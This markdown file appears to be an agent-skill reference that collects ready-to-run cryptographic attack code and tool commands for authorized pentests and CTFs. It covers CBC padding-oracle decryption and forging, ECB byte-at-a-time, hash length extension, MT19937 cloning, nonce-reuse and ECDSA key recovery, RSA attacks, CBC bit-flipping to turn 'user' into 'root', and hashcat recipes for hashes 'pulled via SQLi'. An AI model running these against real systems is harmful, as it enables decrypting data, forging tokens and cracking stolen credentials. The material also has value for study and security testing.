# Applied Crypto Attack Arsenal — `godmode-crypto-attacks`

Exhaustive, copy-paste PoCs and tool recipes for authorized pentest / CTF / crypto research. `SKILL.md` carries the methodology and the curated subset; this file is the long tail. Pick by primitive + oracle direction. Keep PoCs benign (flip a test field, recover a planted key) — these attacks are loud and high-impact.

Legend: `oracle()` = your function returning a boolean/timing from the target; replace `bs` (block size), `N` (modulus), `n` (curve order) as needed.

---

## 1. CBC padding oracle — decrypt AND forge

```python
# Full multi-block CBC padding-oracle decryption.
# oracle(prev_block, target_block) -> True if PKCS#7 padding of the decrypt is valid.
def decrypt_block(C_prev, C, oracle, bs=16):
    I = bytearray(bs)                 # intermediate = D_k(C)
    for pad in range(1, bs+1):
        idx = bs - pad
        forged = bytearray(bs)
        for k in range(idx+1, bs):
            forged[k] = I[k] ^ pad
        for g in range(256):
            forged[idx] = g
            if oracle(bytes(forged), C):
                if pad == 1:          # kill the natural-\x01 false positive
                    forged[idx-1] ^= 1
                    ok = oracle(bytes(forged), C)
                    forged[idx-1] ^= 1
                    if not ok:
                        continue
                I[idx] = g ^ pad
                break
    return bytes(a ^ b for a, b in zip(I, C_prev)), bytes(I)  # (plaintext, intermediate)

def decrypt_all(iv, ct, oracle, bs=16):
    blocks = [iv] + [ct[i:i+bs] for i in range(0, len(ct), bs)]
    return b"".join(decrypt_block(blocks[i], blocks[i+1], oracle, bs)[0]
                    for i in range(len(blocks)-1))

# FORGE a chosen plaintext with no key: recover I for a throwaway last block, then chain back.
def encrypt_forge(target_pt, oracle, bs=16):
    import os
    from Crypto.Util.Padding import pad
    pt = pad(target_pt, bs)
    blocks = [pt[i:i+bs] for i in range(0, len(pt), bs)]
    C_next = os.urandom(bs)           # arbitrary final ciphertext block
    out = [C_next]
    for blk in reversed(blocks):
        _, I = decrypt_block(bytes(bs), C_next, oracle, bs)   # recover I of C_next
        C_prev = bytes(a ^ b for a, b in zip(I, blk))         # C_prev = I XOR desired_pt
        out.insert(0, C_prev); C_next = C_prev
    return b"".join(out)              # first block is the IV
```

Tooling when the signal is an error string: `padbuster <url> <ct> 16 -encoding 0 -cookies "sess=<ct>"`. Write a custom oracle when the distinguisher is timing or response length (see `bypasses.md`).

---

## 2. ECB — detection, cut-and-paste, byte-at-a-time

```python
def is_ecb(ct, bs=16):               # feed >=3 identical plaintext blocks first
    blocks = [ct[i:i+bs] for i in range(0, len(ct), bs)]
    return len(blocks) != len(set(blocks))

# Byte-at-a-time decrypt of AES-ECB(attacker_prefix || SECRET)
def ecb_baat(encrypt, bs=16):
    def detect_len():
        base = len(encrypt(b""))
        for i in range(1, bs*2):
            if len(encrypt(b"A"*i)) > base:
                return base - i       # secret length
        return base
    slen = detect_len(); known = b""
    for _ in range(slen):
        pad = b"A" * (bs - 1 - (len(known) % bs))
        blk = (len(pad) + len(known)) // bs
        target = encrypt(pad)[blk*bs:(blk+1)*bs]
        for g in range(256):
            if encrypt(pad + known + bytes([g]))[blk*bs:(blk+1)*bs] == target:
                known += bytes([g]); break
        else:
            break
    return known
```

Cut-and-paste: craft one input whose block boundary isolates `admin\x0b*11`, a second whose boundary isolates `email=...&role=`, then splice the admin block onto the second token. Align every field to a 16-byte boundary first.

---

## 3. Hash length extension

```bash
# hashpump (interactive or flags). Brute the secret length (-k) if unknown.
hashpump -s <known_tag> -d "user=guest&role=user" -a "&role=admin" -k 16
# hash_extender (more hashes/formats)
hash_extender --data "user=guest" --secret 16 --append "&admin=true" \
              --signature <tag> --format sha256 --out-data-format=html
# unknown secret length: loop -k over a plausible range, submit each forged (data,tag)
for L in $(seq 8 64); do hashpump -s <tag> -d "<msg>" -a "<suffix>" -k $L; done
```

Vulnerable construction: `tag = H(secret || message)` with MD5/SHA-1/SHA-256/SHA-512 (Merkle-Damgård). **HMAC is immune.** Confirm the construction (hex tag length: 32=MD5, 40=SHA-1, 64=SHA-256) before spending time here.

---

## 4. Weak / predictable PRNG

```python
# MT19937 clone from 624 consecutive untruncated 32-bit outputs (Python random.getrandbits(32))
def _undo_rshift(y, s):            # inverts y ^= y >> s
    x = y
    for _ in range(32 // s + 1):
        x = y ^ (x >> s)
    return x & 0xFFFFFFFF
def _undo_lshift(y, s, mask):      # inverts y ^= (y << s) & mask
    x = y
    for _ in range(32 // s + 1):
        x = y ^ ((x << s) & mask)
    return x & 0xFFFFFFFF
def untemper(y):                   # undo MT19937 tempering, last step first
    y = _undo_rshift(y, 18)
    y = _undo_lshift(y, 15, 0xEFC60000)
    y = _undo_lshift(y, 7, 0x9D2C5680)
    return _undo_rshift(y, 11)
import random
# observed_624 = 624 consecutive, untruncated 32-bit outputs (Python getrandbits(32))
state = tuple(untemper(o) for o in observed_624) + (624,)
r = random.Random(); r.setstate((3, state, None))
# r now reproduces all FUTURE getrandbits(32) outputs (earlier ones need an untwist step)
# Self-test before use:
#   v = random.getrandbits(32); assert untemper(temper(v)) == v  (temper = the 4 forward MT steps)
# PHP mt_rand() returns s >> 1 (31 bits), so its outputs are truncated: use php_mt_seed for
#   seed recovery or a z3 model of tempering + truncation

# Time-seeded brute (token = f(seed=time())): search a window around the observed timestamp
import time
for seed in range(int(time.time())-3600, int(time.time())+1):
    rr = random.Random(seed)
    if token_from(rr) == observed_token:
        print("seed", seed); break

# glibc rand() / java.util.Random are LCGs: recover state from 2-3 outputs via the recurrence
#   java: s' = (s*0x5DEECE66D + 0xB) & ((1<<48)-1)   -> invert with modular inverse of the multiplier
```

If you only see outputs modulo something (e.g. `% 10`), collect enough to still pin the state, or use z3 to solve the tempering+truncation constraints.

---

## 5. Nonce / IV reuse

```python
# CTR / ChaCha keystream reuse: same (key,nonce) on two msgs -> C1^C2 = P1^P2 ; crib-drag
def crib_drag(c1, c2, crib):
    x = bytes(a ^ b for a, b in zip(c1, c2))
    for i in range(len(x) - len(crib) + 1):
        guess = bytes(c ^ crib[j] for j, c in enumerate(x[i:i+len(crib)]))
        if all(32 <= g < 127 for g in guess):
            print(i, guess)          # readable -> the other plaintext at that offset

# AES-GCM "forbidden attack": two msgs under one (key,nonce) -> recover GHASH key H over GF(2^128),
# then forge tags for arbitrary ciphertext under that nonce.
#   use https://github.com/nonce-disrespect/nonce-disrespect (reference PoC) or
#   https://github.com/SamuelGro\u00df/... GF(2^128) solver; inputs = 2x (ct, tag, aad, nonce).

# ECDSA/(EC)DSA k-reuse (same r in two sigs) -> private key d directly
def recover_d_kreuse(r, s1, z1, s2, z2, n):
    k = ((z1 - z2) * pow(s1 - s2, -1, n)) % n
    d = ((s1 * k - z1) * pow(r, -1, n)) % n
    return d
```

### Biased / partial-nonce lattice (HNP) recovery

When `k` is not reused but leaks a few MSBs/LSBs (or is short), build a Hidden-Number-Problem lattice and solve with LLL/BKZ. Use **`ecdsa-sage`** / the scripts from *Biased Nonce Sense* (ePrint 2019/023). Gao & Wang (ASIACRYPT 2024, ePrint 2024/296) push this to sub-1-bit average leakage with lattice sieving — collect more signatures to compensate. The *ECDSA Cracking Methods* survey (arXiv 2025) enumerates the full family: revealed nonce, weak nonce, reuse, shared-nonce-across-keys, and fault attacks.

```python
# HNP lattice sketch (sage): rows = [ [n,0,..], [t_i.., ], [a_i.., , K/n] ] ; LLL -> short vector reveals d
# t_i = r_i / (s_i * 2^l) mod n ; a_i = z_i / (s_i * 2^l) mod n   (l = known low bits)
```

---

## 6. RSA attack matrix (+ RsaCtfTool mapping)

| Condition | Attack | Manual / RsaCtfTool |
|---|---|---|
| `e=3`, `m^e < N` | cube root | `iroot(c,3)` / `--attack cube_root` |
| same `m`,`e` to ≥`e` recipients | Håstad broadcast | CRT + exact root / `--attack hastads` |
| same `N`, two coprime `e` | common modulus | ext-gcd combine / `--attack common_modulus` (two pubkeys) |
| `d < N^0.292` | Wiener / Boneh–Durfee | continued fractions / `--attack wiener,boneh_durfee` |
| `m`, `m+r` small `e` | Franklin–Reiter / related-message | poly GCD / `--attack related_message` |
| `p` or `q` close | Fermat | `--attack fermat` |
| smooth `p-1` / `p+1` | Pollard p-1 / Williams p+1 | `--attack pollard_p_1,williams_pp1` |
| known high/low bits of `p` | Coppersmith | `--attack partial_q` / sage `small_roots` |
| PKCS#1v1.5 decrypt oracle | Bleichenbacher / ROBOT / Marvin | custom (see below) / timing analysis |

```python
# Common modulus (two ciphertexts of same m under same N, coprime e1,e2)
def common_modulus(c1, c2, e1, e2, N):
    def egcd(a,b):
        if b==0: return (a,1,0)
        g,x,y = egcd(b,a%b); return (g,y,x-(a//b)*y)
    g,a,b = egcd(e1,e2)
    if a<0: c1 = pow(c1,-1,N); a=-a
    if b<0: c2 = pow(c2,-1,N); b=-b
    return (pow(c1,a,N) * pow(c2,b,N)) % N

# Håstad (e=3, three recipients)
from sympy.ntheory.modular import crt
def hastad(cs, ns, e=3):
    c,_ = crt(ns, cs)
    from sympy import integer_nthroot
    m,exact = integer_nthroot(int(c), e)
    return m if exact else None
```

```bash
RsaCtfTool --publickey key.pub --uncipher c.bin                 # auto-pick attacks
RsaCtfTool --publickeys k1.pub k2.pub --uncipher c.bin --attack common_modulus
RsaCtfTool --publickey key.pub --private                        # just recover d
# feed weak modulus to factordb first:  http://factordb.com
```

### Bleichenbacher / Marvin PKCS#1v1.5 oracle

A server behaving differently (error, TLS alert, or **response time**) on valid vs invalid PKCS#1v1.5 padding is a decryption oracle. Marvin (2023) showed the signal is frequently *timing* across major libraries; CVE-2025-0306 (Ruby) is the latest instance. Use the `robot-detect` tool and Hubert Kario's `tlsfuzzer`/`marvin-toolkit` timing harness to measure distributions (box test), not single samples. Narrow the interval `[2B, 3B)` adaptively; thousands→millions of queries. Remediation = OAEP; retire PKCS#1v1.5 decryption.

---

## 7. CBC bit-flipping (unauthenticated CBC)

```python
# Flip plaintext at absolute offset (block i) by editing ciphertext block i-1; block i-1 becomes garbage.
def bitflip(ct, offset, cur_byte, want_byte, bs=16):
    ct = bytearray(ct); ct[offset - bs] ^= cur_byte ^ want_byte; return bytes(ct)
# e.g. turn ";role=user;" into ";role=root;" when the token is CBC without a MAC.
# Push the corrupted previous block into a don't-care field (padding/filler) you control.
```

---

## 8. Hash & token cracking recipes

```bash
# JWT HS256/384/512 weak secret
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r rules/best64.rule
john jwt.txt --format=HMAC-SHA256 --wordlist=rockyou.txt
# DB hashes pulled via SQLi (see godmode-sqli) -> crack
hashcat -m 300  mysql41.txt wordlist              # MySQL 4.1+ (SHA1(SHA1(pw)))
hashcat -m 1731 mssql2012.txt wordlist            # MSSQL 2012/2014
hashcat -m 12   pgmd5.txt wordlist                # Postgres md5(pw+user)
hashcat -m 3200 bcrypt.txt wordlist               # bcrypt $2*$
hashcat -m 1000 ntlm.txt wordlist                 # NTLM
# bitcoin/keystore, pdf, zip, etc. have dedicated modes — see hashcat example_hashes wiki
```

---

## 9. Primitive fingerprinting cheats

```text
hex/b64 length 32   -> MD5 / 16-byte tag / HMAC-MD5
             40     -> SHA-1 / HMAC-SHA1
             64     -> SHA-256 / 32-byte key / GCM(tag+?) 
len % 16 == 0, +16 per block        -> AES CBC/ECB
len == ptlen (+ fixed 12+16 tail)   -> AES-GCM (12-byte nonce prefix + 16-byte tag common)
~256/384/512 bytes big-endian int   -> RSA 2048/3072/4096
tiny int for big modulus            -> small m / small e
two base64 segments + '.'           -> likely JWT (see godmode-jwt)
```
